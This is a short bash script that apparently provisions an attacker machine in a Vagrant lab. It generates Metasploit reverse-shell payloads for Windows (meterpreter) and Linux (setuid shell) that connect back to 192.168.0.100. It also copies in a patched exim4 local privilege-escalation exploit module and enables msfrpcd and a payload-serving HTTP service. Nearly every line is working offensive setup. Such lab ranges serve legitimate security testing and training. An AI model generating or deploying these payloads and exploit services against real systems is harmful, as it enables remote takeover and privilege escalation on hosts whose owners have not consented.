#!/bin/bash

echo "Bootstrapping attacker"
sudo systemctl stop NetworkManager.service

PAYLOAD_DIR=/opt/payloads
mkdir -p "$PAYLOAD_DIR"

msfvenom --payload windows/x64/meterpreter_reverse_tcp LHOST=192.168.0.100 LPORT=4444 --format exe --out "$PAYLOAD_DIR/windows_x64_reverse_meterpreter_4444.exe" --platform windows --arch x64
msfvenom --payload linux/x64/shell_reverse_tcp LHOST=192.168.0.100 LPORT=8183 PrependSetuid=true PrependSetgid=true --format elf --out "$PAYLOAD_DIR/linux_x64_reverse_shell_8183.elf" --platform linux --arch x64

cp /vagrant/patches/exim4_deliver_message_priv_esc.rb /usr/share/metasploit-framework/modules/exploits/linux/local/exim4_deliver_message_priv_esc.rb # TODO: Remove once upstream has the fix
cp /vagrant/systemd/msfrpcd.service /etc/systemd/system/
cp /vagrant/systemd/payload-http.service /etc/systemd/system/
cp /vagrant/systemd/routes.service /etc/systemd/system/

systemctl daemon-reload
systemctl enable --now msfrpcd.service payload-http.service routes.service